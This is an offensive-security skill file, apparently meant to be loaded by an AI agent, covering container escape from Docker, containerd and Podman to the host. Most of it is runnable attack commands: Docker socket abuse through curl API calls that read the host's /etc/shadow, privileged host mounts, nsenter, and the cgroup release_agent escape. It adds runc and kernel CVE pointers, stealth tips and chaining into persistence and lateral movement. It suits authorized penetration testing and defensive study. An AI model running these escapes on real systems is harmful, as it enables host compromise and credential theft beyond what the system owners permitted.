---
name: offensive-container-escape
description: 'Breaks out of Docker, containerd, and Podman containers to reach the
  underlying host operating system. Covers privileged container breakout via host
  filesystem mount and nsenter, Docker socket abuse through /var/run/docker.sock to
  spawn a host-mounted container, Linux capability exploitation (CAP_SYS_ADMIN mount
  and cgroup manipulation, CAP_SYS_PTRACE cross-namespace process injection,
  CAP_DAC_READ_SEARCH open_by_handle_at shocker), cgroup v1 notify_on_release escape,
  runc CVEs (CVE-2019-5736 /proc/self/exe overwrite, CVE-2024-21626 Leaky Vessels fd
  leak), kernel exploits from containers (DirtyPipe CVE-2022-0847), and Dockerfile
  misconfigurations (--privileged, host namespace sharing). Enumeration with deepce,
  CDK, amicontained, and capsh. Use when you land inside a containerized environment
  and need to reach the underlying host, or when assessing container runtime security
  posture. Activates for Docker escape, container breakout, privileged container,
  nsenter, cgroup escape, Docker socket, runc CVE, deepce, CDK, amicontained.

  '
domain: cybersecurity
subdomain: cloud-security
tags:
- container
- docker
- escape
- cgroup
- runc
- capabilities
- ATT&CK-T1611
- ATT&CK-T1610
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) -- re-authored for Hannibal'
license: MIT
mitre_attack:
- T1611
- T1610
- T1068
related_skills:
- offensive-k8s-attacks
- offensive-persistence
- offensive-lateral-movement
---
# Offensive: Container Escape and Breakout

## When to Use

Use this skill when you have a shell inside a container and need to break out to the host
OS. Container isolation depends on Linux namespaces, cgroups, seccomp profiles,
AppArmor/SELinux, and dropped capabilities. Every misconfiguration in these layers is an
escape vector. The most common real-world paths are: privileged containers (all capabilities,
no seccomp), exposed Docker sockets, dangerous capabilities (CAP_SYS_ADMIN), and unpatched
runtimes (runc < 1.0.0-rc6).

The escape priority order is: (1) Docker socket if mounted, (2) privileged mode,
(3) CAP_SYS_ADMIN + cgroup v1, (4) runtime CVEs, (5) kernel exploits. Always enumerate
before attempting -- the wrong technique wastes time and creates noise.

**Authorization:** Container escape crosses a trust boundary. Confirm the host OS, the
container orchestrator (Docker standalone vs. Kubernetes), and the cloud account are in
scope. On Kubernetes, escaping a pod reaches the node -- verify node-level access is
permitted.

## Prerequisites

- A shell inside the container (reverse shell, kubectl exec, docker exec)
- deepce, CDK, or amicontained for automated enumeration (optional but recommended)
- `capsh` or `/proc/1/status` for manual capability inspection
- Outbound network for reverse shell or C2 (for post-escape persistence)

## The Isolation Gate (read first -- non-negotiable)

**A container running with default Docker security (no --privileged, no extra capabilities,
default seccomp profile, no host namespace sharing, no socket mounts) is not trivially
escapable.** Do not report "container escape" without demonstrating host access.

**NOT an escape:**
- Reading /.dockerenv or seeing container IDs in /proc/1/cgroup -- that confirms you are
  containerized, not that you escaped.
- Listing capabilities with capsh and seeing only the default set -- those are intentionally
  limited and do not enable escape.
- Finding the kernel version maps to a CVE -- a CVE match is a hypothesis, not a shell.

**IS an escape:**
- A shell with host PID namespace (nsenter -t 1 output showing host hostname/processes).
- Reading /etc/shadow from the host filesystem via mount or /proc/1/root.
- Creating a container via Docker socket that mounts the host root.
- Code execution on the host via cgroup release_agent.

## Workflow

### Step 1 -- Confirm containerization and enumerate capabilities

```bash
# Detect container environment
ls -la /.dockerenv 2>/dev/null && echo "Docker container"
cat /proc/1/cgroup 2>/dev/null | grep -qE 'docker|kubepods|containerd' && echo "Containerized"
cat /proc/1/cmdline | tr '\0' ' '

# Enumerate capabilities (the key to choosing your escape path)
capsh --print 2>/dev/null || cat /proc/1/status | grep -i cap
# Decode raw hex: capsh --decode=0000003fffffffff

# Check for host namespace sharing
ip addr show  # Host IPs visible = hostNetwork
ps aux        # Host processes visible = hostPID
```

### Step 2 -- Check for Docker socket (fastest escape)

```bash
# Docker socket gives full Docker daemon control
ls -la /var/run/docker.sock /run/docker.sock 2>/dev/null
test -w /var/run/docker.sock && echo "WRITABLE"

# Escape: spawn a privileged container mounting the host root
docker -H unix:///var/run/docker.sock run --rm -it --privileged \
  --pid=host --net=host -v /:/mnt/host alpine chroot /mnt/host bash

# Without docker CLI -- use the API directly with curl
curl -s --unix-socket /var/run/docker.sock \
  -X POST http://localhost/containers/create \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["/bin/sh","-c","cat /mnt/host/etc/shadow"],
       "HostConfig":{"Privileged":true,"Binds":["/:/mnt/host"]}}'
# Start the container with the returned ID
curl -s --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/containers/CONTAINER_ID/start"
```

### Step 3 -- Privileged container breakout

```bash
# If running with --privileged: mount the host filesystem
fdisk -l 2>/dev/null || lsblk
mkdir -p /mnt/host
mount /dev/sda1 /mnt/host
cat /mnt/host/etc/shadow

# Or use nsenter to enter all host namespaces (requires hostPID)
nsenter -t 1 -m -u -i -n -p -- bash
hostname  # Should show the host hostname
```

### Step 4 -- cgroup v1 release_agent escape (CAP_SYS_ADMIN)

```bash
# Requires CAP_SYS_ADMIN and cgroup v1 (stat -fc %T /sys/fs/cgroup/ = tmpfs)
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release

# Find the container's path on the host filesystem
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent

# Write a command that executes ON THE HOST
cat > /cmd <<'EOF'
#!/bin/bash
id > /output
cat /etc/hostname >> /output
EOF
chmod +x /cmd

# Trigger: put a process in the cgroup and let it exit
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs && exit"
sleep 1
cat /output
```

### Step 5 -- Runtime CVE exploitation

```bash
# CVE-2019-5736 (runc < 1.0.0-rc6): overwrite host runc binary
runc --version 2>/dev/null
# The exploit overwrites /proc/self/exe (pointing to runc) during exec
# Next docker exec/run on ANY container executes the attacker payload
# PoC: github.com/Frichetten/CVE-2019-5736-PoC

# CVE-2024-21626 (runc <= 1.1.11): leaked fd to host CWD
# WORKDIR /proc/self/fd/8 in a Dockerfile references the host filesystem
# Build-time or run-time exploitation gives host file access

# CVE-2022-0847 DirtyPipe (kernel 5.8-5.16.10): works from inside containers
# Overwrites read-only files via pipe page cache poisoning (shared kernel)
uname -r  # Check if vulnerable
```

## Escape Vector Reference

| Vector | Requirement | Detection Risk |
|--------|------------|----------------|
| Docker socket | /var/run/docker.sock mounted + writable | Medium -- new container creation logged |
| Privileged + mount | --privileged flag | Low -- mount is local |
| nsenter (hostPID) | hostPID: true | Medium -- nsenter in audit log |
| cgroup release_agent | CAP_SYS_ADMIN + cgroup v1 | High -- cgroup writes detectable |
| CVE-2019-5736 | runc < 1.0.0-rc6 | High -- runc binary modified |
| CVE-2024-21626 | runc <= 1.1.11 | Low -- fd access is subtle |
| Kernel exploit | Vulnerable kernel version | High -- exploit artifacts |

## Validation Gate (before reporting)

1. **What did you actually achieve?** Host shell (show hostname, id, /etc/shadow),
   host filesystem read/write (show a host-only file), or code execution on the host
   (show the release_agent output). Detecting containerization is not an escape.
2. **What does the victim lose?** Full host compromise (all containers, host OS,
   potentially the entire node in Kubernetes) vs. read-only access to specific files.
   State the blast radius.
3. **Reproducible in scope?** The escape vector (socket, capability, CVE) is
   documented, the container is in scope, and the technique works from the current
   container configuration.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Namespace** | Linux kernel isolation primitive (PID, net, mount, user, IPC, UTS) -- containers use all six |
| **Capability** | Fine-grained kernel privilege (e.g., CAP_SYS_ADMIN replaces most of root's power) |
| **cgroup** | Control group for resource limits; v1 release_agent is the classic escape mechanism |
| **seccomp** | Syscall filter -- blocks dangerous calls like mount, ptrace, and kexec in default Docker profile |
| **runc** | OCI container runtime that sets up namespaces/cgroups; its CVEs are container-escape CVEs |

## Tools & Systems

- **deepce** -- Docker enumeration and privilege-escalation checker (shell script, no deps)
- **CDK** -- zero-dependency container penetration toolkit (Go binary)
- **amicontained** -- inspects container runtime, capabilities, and seccomp profile
- **capsh** -- decode and display Linux capabilities from /proc
- **nsenter** -- enter namespaces of another process (util-linux)
- **docker / ctr** -- Docker and containerd CLI for socket-based escape

## Common Pitfalls

- **Attempting cgroup escape on cgroup v2.** The release_agent mechanism does not exist
  in cgroup v2 unified hierarchy. Check with `stat -fc %T /sys/fs/cgroup/`.
- **Assuming --privileged without checking.** Test with `ip link add dummy0 type dummy`
  (needs CAP_NET_ADMIN) or `mount -t tmpfs none /tmp/test` (needs CAP_SYS_ADMIN).
- **Ignoring seccomp.** Even with CAP_SYS_ADMIN, the default Docker seccomp profile
  blocks mount and other escape-enabling syscalls. Check `/proc/1/status | grep Seccomp`.
- **Using kernel exploits without confirming the kernel version range.** DirtyPipe is
  5.8-5.16.10 only; DirtyCow is < 4.8.3. A wrong version wastes time and crashes the host.
- **Creating noisy containers via Docker socket.** `docker ps` shows them immediately.
  Use `--rm` and short-lived containers for stealth.

## Related Skills & Chains

- **offensive-k8s-attacks** -- on Kubernetes, a container escape reaches the node; chain
  with RBAC exploitation and cloud metadata pivots for cluster-wide compromise.
- **offensive-persistence** -- after escaping to the host, establish persistence via
  crontab, SSH keys, or systemd services.
- **offensive-lateral-movement** -- from the escaped host, pivot to other nodes in the
  cluster or network using stolen credentials and SSH keys.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from public
research by Trail of Bits, Aqua Security (Threat Alert series), NCC Group, and the OCI
runtime specification.*
